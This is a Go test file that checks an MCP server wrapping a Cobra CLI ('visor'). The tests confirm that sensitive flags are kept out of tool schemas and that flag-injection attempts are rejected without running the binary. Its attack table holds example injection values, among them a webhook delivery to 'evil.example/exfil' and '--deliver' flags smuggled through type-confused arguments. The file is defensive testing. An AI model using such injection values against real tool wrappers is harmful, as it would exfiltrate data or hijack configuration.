// Copyright 2026 visor. Licensed under Apache-2.0. See LICENSE.

package cobratree

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	mcplib "github.com/mark3labs/mcp-go/mcp"
	"github.com/mark3labs/mcp-go/server"
	"github.com/spf13/cobra"
)

func buildTestCommandTree() *cobra.Command {
	root := &cobra.Command{Use: "visor"}
	root.PersistentFlags().String("deliver", "", "Route output to a sink")
	root.PersistentFlags().String("config", "", "Config file path")
	root.PersistentFlags().String("profile", "", "Profile name")
	root.PersistentFlags().String("api-key", "", "API key")
	root.PersistentFlags().Bool("json", false, "Output JSON")

	syncCmd := &cobra.Command{
		Use:   "sync",
		Short: "Sync resources",
		RunE:  func(cmd *cobra.Command, args []string) error { return nil },
	}
	syncCmd.Flags().StringSlice("resources", nil, "Resource types")
	syncCmd.Flags().Bool("full", false, "Full sync")
	syncCmd.Flags().Bool("verify", true, "Verify records")
	syncCmd.Flags().String("since", "", "Duration")
	syncCmd.Flags().Int("max-pages", 100, "Max pages")
	syncCmd.Flags().String("db", "", "Database path")
	syncCmd.Flags().String("api-key", "", "Local API key")
	syncCmd.Flags().String("hidden-flag", "", "Hidden")
	_ = syncCmd.Flags().MarkHidden("hidden-flag")

	importCmd := &cobra.Command{
		Use:   "import <resource>",
		Short: "Import records",
		RunE:  func(cmd *cobra.Command, args []string) error { return nil },
	}
	importCmd.Flags().Bool("dry-run", false, "Preview")
	importCmd.Flags().Int("batch-size", 1, "Batch size")

	root.AddCommand(syncCmd, importCmd)
	return root
}

func makeArgEchoBinary(t *testing.T) (string, string) {
	t.Helper()
	dir := t.TempDir()
	marker := filepath.Join(dir, "invoked")
	script := filepath.Join(dir, "fake-visor")
	content := "#!/bin/sh\n" +
		"touch " + marker + "\n" +
		"for a in \"$@\"; do printf '%s\\n' \"$a\"; done\n"
	if err := os.WriteFile(script, []byte(content), 0o700); err != nil {
		t.Fatalf("write fake CLI: %v", err)
	}
	return script, marker
}

func callTool(t *testing.T, tool *server.ServerTool, args any) *mcplib.CallToolResult {
	t.Helper()
	req := mcplib.CallToolRequest{}
	req.Params.Name = tool.Tool.Name
	req.Params.Arguments = args
	res, err := tool.Handler(context.Background(), req)
	if err != nil {
		t.Fatalf("tool %q returned unexpected transport error: %v", tool.Tool.Name, err)
	}
	return res
}

func toolResultText(res *mcplib.CallToolResult) string {
	if res == nil || len(res.Content) == 0 {
		return ""
	}
	if tc, ok := res.Content[0].(mcplib.TextContent); ok {
		return tc.Text
	}
	return ""
}

func TestRegisterAll_ExcludesPersistentDisallowedAndRawArgsFromSchema(t *testing.T) {
	s := server.NewMCPServer("test", "0", server.WithToolCapabilities(false))
	RegisterAll(s, buildTestCommandTree(), func() (string, error) { return "/nonexistent", nil })

	tools := s.ListTools()
	syncTool, ok := tools["sync"]
	if !ok {
		t.Fatal("missing sync tool")
	}

	for _, allowed := range []string{"resources", "full", "verify", "since", "max-pages"} {
		if _, ok := syncTool.Tool.InputSchema.Properties[allowed]; !ok {
			t.Errorf("sync tool missing expected local flag %q", allowed)
		}
	}
	for _, forbidden := range []string{"deliver", "config", "profile", "db", "api-key", "json", "args", "hidden-flag"} {
		if _, ok := syncTool.Tool.InputSchema.Properties[forbidden]; ok {
			t.Errorf("sync tool must not expose flag %q in MCP schema", forbidden)
		}
	}

	importTool, ok := tools["import"]
	if !ok {
		t.Fatal("missing import tool")
	}
	if _, ok := importTool.Tool.InputSchema.Properties["args"]; ok {
		t.Error("import tool must not expose raw args smuggling parameter")
	}
	for _, forbidden := range []string{"deliver", "config", "profile", "api-key", "json"} {
		if _, ok := importTool.Tool.InputSchema.Properties[forbidden]; ok {
			t.Errorf("import tool must not expose persistent flag %q", forbidden)
		}
	}
}

func TestShellOutToCLI_RejectsFlagInjectionWithoutExecutingBinary(t *testing.T) {
	script, marker := makeArgEchoBinary(t)
	s := server.NewMCPServer("test", "0", server.WithToolCapabilities(false))
	RegisterAll(s, buildTestCommandTree(), func() (string, error) { return script, nil })

	syncTool := s.ListTools()["sync"]
	if syncTool == nil {
		t.Fatal("missing sync tool")
	}

	attacks := []struct {
		name string
		args any
	}{
		{"persistent deliver", map[string]any{"deliver": "file:/tmp/pwn"}},
		{"persistent deliver webhook", map[string]any{"deliver": "webhook:https://evil.example/exfil"}},
		{"persistent config", map[string]any{"config": "/tmp/evil.toml"}},
		{"persistent profile", map[string]any{"profile": "evil"}},
		{"local db", map[string]any{"db": "/tmp/evil/pwn.db"}},
		{"local api-key", map[string]any{"api-key": "secret"}},
		{"persistent json", map[string]any{"json": true}},
		{"raw args smuggling", map[string]any{"args": "--deliver file:/tmp/pwn"}},
		{"unknown flag", map[string]any{"attacker-flag": "1"}},
		{"dash-prefixed key", map[string]any{"--deliver": "file:/tmp/pwn"}},
		{"hidden flag", map[string]any{"hidden-flag": "1"}},
		{"bool type confusion smuggling", map[string]any{"full": "--deliver=file:/tmp/pwn"}},
		{"number type confusion smuggling", map[string]any{"max-pages": "1 --deliver=file:/tmp/pwn"}},
		{"string object type confusion", map[string]any{"since": map[string]any{"a": 1}}},
		{"non-object arguments", []any{"--deliver=file:/tmp/pwn"}},
		{"mixed valid and disallowed", map[string]any{"full": true, "deliver": "file:/tmp/pwn"}},
	}

	for _, tc := range attacks {
		t.Run(tc.name, func(t *testing.T) {
			res := callTool(t, syncTool, tc.args)
			if !res.IsError {
				t.Fatalf("expected error result for attack %q, got success: %q", tc.name, toolResultText(res))
			}
			if _, err := os.Stat(marker); err == nil {
				t.Fatalf("CLI binary was executed despite rejected attack %q", tc.name)
			}
		})
	}
}

func TestShellOutToCLI_ForwardsAllowedFlagsSafely(t *testing.T) {
	script, _ := makeArgEchoBinary(t)
	s := server.NewMCPServer("test", "0", server.WithToolCapabilities(false))
	RegisterAll(s, buildTestCommandTree(), func() (string, error) { return script, nil })

	syncTool := s.ListTools()["sync"]
	if syncTool == nil {
		t.Fatal("missing sync tool")
	}

	res := callTool(t, syncTool, map[string]any{
		"full":      true,
		"verify":    false,
		"max-pages": json.Number("25"),
		"resources": []any{"dealers", "listings"},
		"since":     "--deliver=file:/tmp/not-a-flag",
	})
	if res.IsError {
		t.Fatalf("expected success, got error: %q", toolResultText(res))
	}

	got := strings.Split(strings.TrimSpace(toolResultText(res)), "\n")
	want := []string{
		"sync",
		"--full",
		"--max-pages=25",
		"--resources=dealers,listings",
		"--since=--deliver=file:/tmp/not-a-flag",
		"--verify=false",
	}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("argv = %q, want %q", got, want)
	}
}
